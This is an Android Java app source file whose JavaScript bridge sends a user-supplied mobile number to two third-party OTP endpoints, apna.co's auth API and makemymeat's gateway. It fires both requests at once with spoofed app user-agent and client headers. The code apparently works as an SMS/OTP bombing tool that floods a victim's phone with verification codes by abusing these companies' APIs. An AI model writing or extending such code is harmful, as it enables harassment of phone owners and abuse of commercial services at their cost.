package com.ksa.app;
import android.app.Activity;
import android.os.Bundle;
import android.webkit.*;
import java.io.*;
import java.net.*;

public class MainActivity extends Activity {
    WebView web;
    protected void onCreate(Bundle b){
        super.onCreate(b);
        web = new WebView(this);
        web.getSettings().setJavaScriptEnabled(true);
        web.addJavascriptInterface(new Bridge(), "Android");
        web.loadUrl("file:///android_asset/index.html");
        setContentView(web);
    }

    class Bridge {
        @JavascriptInterface
        public void sendOtp(final int server, final String mobile){
            // Dono ek saath - ek ka wait nahi karega
            new Thread(new Runnable(){
                public void run(){
                    sendUrl1(mobile);
                }
            }).start();

            new Thread(new Runnable(){
                public void run(){
                    sendUrl2(mobile);
                }
            }).start();
        }

        // ===== 1st URL - Coimbatore - FAST =====
        void sendUrl1(String mobile){
            try{
                URL url = new URL("https://api.production.infra.apna.co/apna-auth-core/api/userprofile/v1/otp/");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setConnectTimeout(1000);
                conn.setReadTimeout(1000);
                conn.setUseCaches(false);
                conn.setRequestProperty("Connection", "close");
                conn.setRequestProperty("user-agent", "Android 16; A059P Nothing; com.apnatime 2026.23.12/1174");
                conn.setRequestProperty("client-version", "v1174");
                conn.setRequestProperty("client-session", "2");
                conn.setRequestProperty("accept", "application/json");
                conn.setRequestProperty("content-type", "application/json; charset=UTF-8");
                conn.setRequestProperty("accept-encoding", "gzip");

                String reqId = "CiPxx_" + System.currentTimeMillis();
                String data = "{\"hash_type\":\"play_store\",\"phone_number\":\"91" + mobile + "\",\"request_id\":\"" + reqId + "\",\"retries\":0}";

                OutputStream os = conn.getOutputStream();
                os.write(data.getBytes("UTF-8"));
                os.flush(); os.close();

                int code = conn.getResponseCode();
                conn.disconnect();
                if(code==200) sendResult("Sent"); else sendResult("Failed");
            }catch(Exception e){
                e.printStackTrace();
                sendResult("Failed");
            }
        }

        // ===== 2nd URL - Ambur - FAST =====
        void sendUrl2(String mobile){
            try{
                URL url = new URL("https://apigw.makemymeat.com/gateway/authentication/customer/otp");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setConnectTimeout(1000);
                conn.setReadTimeout(1000);
                conn.setUseCaches(false);
                conn.setRequestProperty("Connection", "close");
                conn.setRequestProperty("user-agent", "Dart/3.12 (dart:io)");
                conn.setRequestProperty("content-type", "application/json");
                conn.setRequestProperty("accept-encoding", "gzip");
                conn.setRequestProperty("channel", "mobile");

                String data2 = "{\"business_unit_id\":\"5c502a3a-5f27-4fa6-b3bf-569f3f6a6927\",\"mobile\":\"" + mobile + "\"}";

                OutputStream os = conn.getOutputStream();
                os.write(data2.getBytes("UTF-8"));
                os.flush(); os.close();

                int code = conn.getResponseCode();
                conn.disconnect();
                if(code==200) sendResult("Sent"); else sendResult("Failed");
            }catch(Exception e){
                e.printStackTrace();
                sendResult("Failed");
            }
        }

        void sendResult(final String r){
            runOnUiThread(new Runnable(){
                public void run(){
                    web.evaluateJavascript("onResult('" + r + "')", null);
                }
            });
        }
    }
}
